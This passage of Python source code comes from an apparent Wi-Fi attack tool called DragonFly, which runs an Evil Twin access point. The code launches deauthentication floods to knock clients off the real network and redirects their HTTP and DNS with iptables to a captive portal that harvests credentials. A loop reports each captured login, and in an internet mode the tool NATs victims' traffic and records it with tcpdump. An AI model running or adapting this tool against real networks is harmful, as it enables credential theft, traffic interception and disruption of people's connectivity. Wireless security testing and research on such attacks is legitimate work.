            handle.write(self.build_dnsmasq_config(ap_iface))

        log_path = os.path.join(session_dir, "dnsmasq.log")
        proc = self._start_logged("dnsmasq", ["sudo", "dnsmasq", "-C", conf_path, "-d"], log_path)
        time.sleep(1.2)
        if proc.poll() is not None:
            detail = self._read_log(log_path)
            hint = ""
            if "address already in use" in detail.lower():
                hint = (
                    f" Another service is using DNS port {DNS_PORT} "
                    "or DHCP port 67."
                )
            raise RuntimeError(f"dnsmasq exited on startup.{hint}{self._last_line(detail)}")
        log("[+] dnsmasq active (DHCP + captive DNS).")

    def _start_web(self, tmp_web: str, session_dir: str, log):
        """Starts the HTTP capture server and verifies it is listening."""
        capture_script = os.path.join(tmp_web, "capture.py")
        if not os.path.isfile(capture_script):
            raise RuntimeError("Capture server script was not generated.")

        log_path = os.path.join(session_dir, "web.log")
        python = sys.executable or "python3"
        proc = self._start_logged("web_server", ["sudo", python, capture_script], log_path)
        time.sleep(1.0)
        if proc.poll() is not None:
            detail = self._read_log(log_path)
            hint = ""
            if "address already in use" in detail.lower() or "errno 98" in detail.lower():
                hint = " Another process is using port 80."
            raise RuntimeError(f"Captive web server exited on startup.{hint}{self._last_line(detail)}")
        log("[+] Captive web server active on port 80.")

    # ------------------------------------------------------------------
    # Deauth
    # ------------------------------------------------------------------

    def _start_single_deauth(self, mon_deauth, ap_iface, target_net, deauth_mode, client_mac, log):
        if not mon_deauth:
            raise RuntimeError("No monitor interface available for deauth.")
        if mon_deauth == ap_iface or share_phy(mon_deauth, ap_iface):
            raise RuntimeError(f"{mon_deauth} shares a radio with {ap_iface}.")
        if deauth_mode == "directed" and client_mac:
            log(f"[*] Directed deauth targeting client: {client_mac}")
        else:
            log("[*] Broadcast deauth (all clients).")
        self.wifi.start_deauth_attack(
            mon_iface=mon_deauth,
            target_net=target_net,
            client_mac=client_mac if deauth_mode == "directed" else None,
            count="0",
            on_output=log,
        )

    # ------------------------------------------------------------------
    # Iptables (dedicated chains, no global flush)
    # ------------------------------------------------------------------

    @staticmethod
    def _iptables(*args, table=None, timeout=5):
        cmd = ["sudo", "iptables", "-w", "5"]
        if table:
            cmd.extend(["-t", table])
        cmd.extend(args)
        return safe_run(cmd, capture_output=True, text=True, timeout=timeout)

    def _chain_exists(self, table: str, chain: str) -> bool:
        result = self._iptables("-n", "-L", chain, table=table)
        return result.returncode == 0

    def _ensure_chain(self, table: str, chain: str):
        if not self._chain_exists(table, chain):
            result = self._iptables("-N", chain, table=table)
            if result.returncode != 0 and not self._chain_exists(table, chain):
                raise RuntimeError(f"Failed to create iptables chain {chain}: {(result.stderr or '').strip()}")

    def _insert_jump(self, table: str, parent: str, iface: str, chain: str):
        check = self._iptables("-C", parent, "-i", iface, "-j", chain, table=table)
        if check.returncode != 0:
            result = self._iptables("-I", parent, "1", "-i", iface, "-j", chain, table=table)
            if result.returncode != 0:
                raise RuntimeError(f"Failed to link {parent} -> {chain}: {(result.stderr or '').strip()}")

    def _insert_rule(self, table: str, parent: str, arguments, chain: str):
        """Inserts a jump with arbitrary match arguments (``-s``, ``-o``...)."""
        args = tuple(arguments)
        check = self._iptables("-C", parent, *args, "-j", chain, table=table)
        if check.returncode == 0:
            return
        result = self._iptables(
            "-I", parent, "1", *args, "-j", chain, table=table
        )
        if result.returncode != 0:
            raise RuntimeError(
                f"Failed to link {parent} -> {chain}: "
                f"{(result.stderr or '').strip()}"
            )

    def _install_iptables(self, ap_iface: str):
        """Redirects HTTP/DNS and allows DHCP in DragonFly's own chains."""
        self._iptables_iface = ap_iface
        self._ensure_chain("nat", NAT_CHAIN)
        self._ensure_chain("filter", INPUT_CHAIN)
        self._iptables("-F", NAT_CHAIN, table="nat")
        self._iptables("-F", INPUT_CHAIN, table="filter")

        self._iptables(
            "-A", NAT_CHAIN, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", f"{GATEWAY}:80",
            table="nat",
        )
        for protocol in ("udp", "tcp"):
            self._iptables(
                "-A", NAT_CHAIN, "-p", protocol, "--dport", "53",
                "-j", "DNAT", "--to-destination", f"{GATEWAY}:{DNS_PORT}",
                table="nat",
            )
        self._iptables(
            "-A", INPUT_CHAIN, "-m", "conntrack", "--ctstate", "RELATED,ESTABLISHED",
            "-j", "ACCEPT", table="filter",
        )
        for protocol, port in (
            ("tcp", "80"),
            ("tcp", "53"),
            ("udp", "53"),
            ("tcp", str(DNS_PORT)),
            ("udp", str(DNS_PORT)),
            ("udp", "67"),
        ):
            self._iptables(
                "-A", INPUT_CHAIN, "-p", protocol, "--dport", port,
                "-j", "ACCEPT", table="filter",
            )

        self._insert_jump("nat", "PREROUTING", ap_iface, NAT_CHAIN)
        self._insert_jump("filter", "INPUT", ap_iface, INPUT_CHAIN)

    def _install_internet_iptables(self, ap_iface: str, upstream_iface: str,
                                   gateway: str, log):
        """
        Installs IPv4 NAT, local DNS, and AP <-> upstream forwarding.

        HTTP is not redirected to a portal: web traffic must exit to the
        Internet. Client DNS queries are redirected to the local dnsmasq so
        it uses the upstream's real DNS servers.
        """
        self._iptables_iface = ap_iface
        self._upstream_iface = upstream_iface
        self._gateway = gateway
        try:
            self._ap_subnet = str(
                ipaddress.IPv4Interface(f"{gateway}/24").network
            )
        except ValueError as exc:
            raise RuntimeError(f"Invalid IPv4 gateway: {gateway}") from exc

        for table, chain in (
            ("nat", NAT_CHAIN),
            ("nat", POST_CHAIN),
            ("filter", INPUT_CHAIN),
            ("filter", FORWARD_CHAIN),
        ):
            self._ensure_chain(table, chain)
            self._iptables("-F", chain, table=table)

        for protocol in ("udp", "tcp"):
            self._iptables(
                "-A", NAT_CHAIN, "-p", protocol, "--dport", "53",
                "-j", "DNAT", "--to-destination", f"{gateway}:{DNS_PORT}",
                table="nat",
            )
        self._iptables(
            "-A", POST_CHAIN, "-s", self._ap_subnet, "-o", upstream_iface,
            "-j", "MASQUERADE", table="nat",
        )

        self._iptables(
            "-A", INPUT_CHAIN, "-m", "conntrack", "--ctstate",
            "RELATED,ESTABLISHED", "-j", "ACCEPT", table="filter",
        )
        for protocol, port in (
            ("tcp", "53"),
            ("udp", "53"),
            ("tcp", str(DNS_PORT)),
            ("udp", str(DNS_PORT)),
            ("udp", "67"),
        ):
            self._iptables(
                "-A", INPUT_CHAIN, "-p", protocol, "--dport", port,
                "-j", "ACCEPT", table="filter",
            )

        self._iptables(
            "-A", FORWARD_CHAIN, "-i", ap_iface, "-o", upstream_iface,
            "-j", "ACCEPT", table="filter",
        )
        self._iptables(
            "-A", FORWARD_CHAIN, "-i", upstream_iface, "-o", ap_iface,
            "-m", "conntrack", "--ctstate", "RELATED,ESTABLISHED",
            "-j", "ACCEPT", table="filter",
        )

        self._insert_jump("nat", "PREROUTING", ap_iface, NAT_CHAIN)
        self._insert_rule(
            "nat", "POSTROUTING", ("-s", self._ap_subnet), POST_CHAIN
        )
        self._insert_jump("filter", "INPUT", ap_iface, INPUT_CHAIN)
        self._insert_rule(
            "filter", "FORWARD",
            ("-i", ap_iface, "-o", upstream_iface), FORWARD_CHAIN,
        )
        self._insert_rule(
            "filter", "FORWARD",
            ("-i", upstream_iface, "-o", ap_iface), FORWARD_CHAIN,
        )
        log(f"[+] NAT active: {self._ap_subnet} -> {upstream_iface} "
            f"(MASQUERADE) and DNS -> {gateway}:{DNS_PORT}.")

    def _delete_jumps(self, table: str, parent: str, chain: str):
        """Deletes any rule in ``parent`` that jumps to our chain."""
        result = self._iptables("-S", parent, table=table)
        if result.returncode != 0:
            return
        for line in (result.stdout or "").splitlines():
            if f"-j {chain}" not in line:
                continue
            parts = line.split()
            if not parts or parts[0] != "-A":
                continue
            self._iptables("-D", *parts[1:], table=table)

    def _cleanup_iptables(self):
        """Removes only the chains and jump rules created by DragonFly."""
        for table, parent, chain in (
            ("nat", "PREROUTING", NAT_CHAIN),
            ("nat", "POSTROUTING", POST_CHAIN),
            ("filter", "INPUT", INPUT_CHAIN),
            ("filter", "FORWARD", FORWARD_CHAIN),
        ):
            self._delete_jumps(table, parent, chain)
            self._iptables("-F", chain, table=table)
            self._iptables("-X", chain, table=table)
        self._iptables_iface = None

    # ------------------------------------------------------------------
    # Sysctl, capture, and Internet loop
    # ------------------------------------------------------------------

    @staticmethod
    def _sysctl_binary() -> str:
        return shutil.which("sysctl") or "/sbin/sysctl"

    @staticmethod
    def _read_sysctl(key: str):
        path = "/proc/sys/" + key.replace(".", "/")
        try:
            with open(path, "r", encoding="ascii") as handle:
                return handle.read().strip()
        except OSError:
            return None

    def _set_sysctl(self, key: str, value: str, log, required: bool = False):
        current = self._read_sysctl(key)
        if current is not None and key not in self._sysctl_state:
            self._sysctl_state[key] = current
        result = safe_run(
            ["sudo", self._sysctl_binary(), "-w", f"{key}={value}"],
            capture_output=True,
            text=True,
            timeout=5,
        )
        if result.returncode != 0:
            message = (
                f"Failed to set {key}={value}: "
                f"{(result.stderr or '').strip()}"
            )
            if required:
                raise RuntimeError(message)
            log(f"[!] {message}")

    def _set_internet_sysctls(self, ap_iface: str, upstream_iface: str, log):
        """Enables IPv4 forwarding and relaxes rp_filter for NAT traffic."""
        self._set_sysctl("net.ipv4.ip_forward", "1", log, required=True)
        for iface in (ap_iface, upstream_iface):
            self._set_sysctl(
                f"net.ipv4.conf.{iface}.rp_filter", "2", log
            )
        self._set_sysctl("net.ipv4.conf.all.rp_filter", "2", log)
        # Prevent clients from trying to bypass the Pi over IPv6.
        self._set_sysctl(
            f"net.ipv6.conf.{ap_iface}.disable_ipv6", "1", log
        )
        log("[+] IPv4 forwarding active and rp_filter set to loose mode.")

    def _restore_sysctls(self, log):
        """Restores original values of modified sysctl settings."""
        if not self._sysctl_state:
            return
        for key, value in reversed(list(self._sysctl_state.items())):
            result = safe_run(
                ["sudo", self._sysctl_binary(), "-w", f"{key}={value}"],
                capture_output=True,
                text=True,
                timeout=5,
            )
            if result.returncode != 0:
                log(f"[!] Failed to restore {key}={value}.")
        self._sysctl_state = {}

    @staticmethod
    def _find_tcpdump() -> str | None:
        found = shutil.which("tcpdump")
        if found:
            return found
        for candidate in _TCPDUMP_CANDIDATES:
            if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
                return candidate
        return None

    def _start_capture(self, ap_iface: str, session_dir: str, log):
        """Captures AP traffic into a pcap file if tcpdump is installed."""
        binary = self._find_tcpdump()
        if not binary:
            log("[!] tcpdump is not installed; pcap capture is disabled.")
            return
        pcap_path = os.path.join(session_dir, "traffic.pcap")
        log_path = os.path.join(session_dir, "capture.log")
        proc = self._start_logged(
            "capture",
            ["sudo", binary, "-i", ap_iface, "-n", "-s", "0", "-U",
             "-w", pcap_path],
            log_path,
        )
        time.sleep(0.8)
        if proc.poll() is not None:
            log(f"[!] tcpdump exited on startup: {self._last_line(self._read_log(log_path))}")
            return
        self._capture_started = True
        log(f"[+] Traffic capture active: {pcap_path}")

    def _internet_loop(self, session_dir: str, ap_iface: str,
                       upstream_iface: str, log, on_client=None):
        """Monitors processes, upstream route, and client DHCP leases."""
        lease_file = os.path.join(session_dir, "dnsmasq.leases")
        seen_clients = set()
        warned = set()
        next_upstream_check = time.monotonic() + 10
        while not self._stop_event.is_set():
            time.sleep(2)
            if not self.pm.is_running("hostapd"):
                log("[!] hostapd stopped unexpectedly; shutting down Evil Twin.")
                break

            for name in ("dnsmasq", "capture"):
                if name == "capture" and not self._capture_started:
                    continue
                if name not in warned and not self.pm.is_running(name):
                    warned.add(name)
                    log(f"[!] {name} stopped; Internet mode may be degraded.")

            if time.monotonic() >= next_upstream_check:
                next_upstream_check = time.monotonic() + 10
                route = find_upstream(ap_iface=ap_iface)
                if not route:
                    if "upstream" not in warned:
                        warned.add("upstream")
                        log("[!] No default route; clients will not have Internet access.")
                elif route.get("iface") != upstream_iface:
                    if "upstream_change" not in warned:
                        warned.add("upstream_change")
                        log(f"[!] Upstream changed to {route.get('iface')}; "
                            f"NAT still targets {upstream_iface}.")

            if not os.path.exists(lease_file):
                continue
            try:
                with open(lease_file, "r", encoding="utf-8", errors="replace") as handle:
                    leases = handle.readlines()
            except OSError:
                continue
            for line in leases:
                parts = line.split()
                if len(parts) < 4:
                    continue
                mac, ip, hostname = parts[1], parts[2], parts[3]
                if ip in seen_clients:
                    continue
                seen_clients.add(ip)
                display = hostname if hostname and hostname != "*" else "no hostname"
                log(f"[+] Client: {ip} ({display}, {mac})")
                if on_client:
                    try:
                        on_client(ip, mac, hostname)
                    except Exception:
                        pass
        log("[*] Internet loop finished.")

    # ------------------------------------------------------------------
    # Credential loop and cleanup
    # ------------------------------------------------------------------

    def _credential_loop(self, cred_log: str, log, on_cred):
        last_lines = 0
        warned = set()
        while not self._stop_event.is_set():
            time.sleep(2)
            if not self.pm.is_running("hostapd"):
                log("[!] hostapd stopped unexpectedly; shutting down Evil Twin.")
                break
            for name in ("dnsmasq", "web_server"):
                if name not in warned and not self.pm.is_running(name):
                    warned.add(name)
                    log(f"[!] {name} stopped; the portal may be incomplete.")

            if not os.path.exists(cred_log):
                continue
            try:
                with open(cred_log, "r") as handle:
                    lines = handle.readlines()
            except OSError:
                continue
            if len(lines) > last_lines:
                for line in lines[last_lines:]:
                    cleaned = line.strip()
                    if not cleaned:
                        continue
                    log(f"[+] Credential: {cleaned}")
                    if on_cred:
                        on_cred(cleaned)
                last_lines = len(lines)

    def _cleanup(self, session_dir, ap_iface: str, monitor_ifaces, log):
        """Stops everything, restores interfaces, and removes our rules."""
        self._stop_event.set()

        try:
            self.wifi.stop_deauth_attack()
        except Exception:
            pass
        if self.multi_deauth:
            try:
                self.multi_deauth.stop()
            except Exception:
                pass
            self.multi_deauth = None

        for name in ("deauth", "capture", "web_server", "dnsmasq", "hostapd"):
            try:
                self.pm.terminate_proc(name, timeout=3)
            except Exception:
                pass
        self._capture_started = False

        self._cleanup_iptables()
        self._restore_sysctls(log)
        self._close_logs()

        for monitor in monitor_ifaces or []:
            if not monitor:
                continue
            try:
                self.wifi.disable_monitor_mode(monitor)
            except Exception as exc:
                log(f"[!] Could not restore {monitor}: {exc}")

        if self._ap_prepared:
            self._restore_ap_interface(ap_iface, log)
            self._ap_prepared = False

        if self._tmp_web:
            shutil.rmtree(self._tmp_web, ignore_errors=True)
            self._tmp_web = None

    def _restore_ap_interface(self, ap_iface: str, log):
        """Returns the AP interface to managed mode and NetworkManager."""
        if not ap_iface:
            return
        safe_run(["sudo", "ip", "link", "set", ap_iface, "down"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "iw", "dev", ap_iface, "set", "type", "managed"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "ip", "addr", "flush", "dev", ap_iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "ip", "link", "set", ap_iface, "up"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        if restore_device(ap_iface):
            log(f"[+] {ap_iface} returned to NetworkManager.")
        else:
            log(f"[!] Could not return {ap_iface} to NetworkManager.")

    # ------------------------------------------------------------------
    # Process and log utilities
    # ------------------------------------------------------------------

    def _start_logged(self, name: str, cmd, log_path: str):
        """Launches a process redirecting stdout/stderr to a session log."""
        handle = open(log_path, "ab", buffering=0)
        try:
            proc = safe_popen(cmd, stdout=handle, stderr=subprocess.STDOUT)
        except Exception:
            handle.close()
            raise
        self._log_handles.append(handle)
        self.pm.register(name, proc)
        return proc

    def _close_logs(self):
        for handle in self._log_handles:
            try:
                handle.close()
            except Exception:
                pass
        self._log_handles.clear()

    @staticmethod
    def _read_log(path: str) -> str:
        try:
            with open(path, "r", errors="replace") as handle:
                return handle.read()
        except OSError:
            return ""

    @staticmethod
    def _last_line(text: str) -> str:
        for line in reversed((text or "").splitlines()):
            cleaned = line.strip()
            if cleaned:
                return f" Detail: {cleaned}"
        return ""

    def _cleanup_previous_processes(self):
        """Kills only orphaned processes belonging to previous attacks."""
        for name in ("deauth_active", "deauth", "web_server", "dnsmasq", "hostapd"):
            try:
                self.pm.terminate_proc(name, timeout=2)
            except Exception:
                pass

        # Targeted patterns: never touch an unrelated hostapd/dnsmasq.
        ProcessManager.pkill("hostapd_evil.conf", full=True)
        ProcessManager.pkill(r"hostapd .*(?:Audit|Auditoria)-[^ ]*/hostapd\.conf", full=True)
        ProcessManager.pkill(r"hostapd .*EvilTwin-NAT-[^ ]*/hostapd\.conf", full=True)
        ProcessManager.pkill("dnsmasq_evil.conf", full=True)
        ProcessManager.pkill(r"dnsmasq .*(?:Audit|Auditoria)-[^ ]*/dnsmasq\.conf", full=True)
        ProcessManager.pkill(r"dnsmasq .*EvilTwin-NAT-[^ ]*/dnsmasq\.conf", full=True)
        ProcessManager.pkill("capture.py", full=True)
        ProcessManager.pkill(r"tcpdump .*EvilTwin-NAT-[^ ]*/traffic\.pcap", full=True)
        ProcessManager.pkill(r"aireplay-ng .*--deauth", full=True)
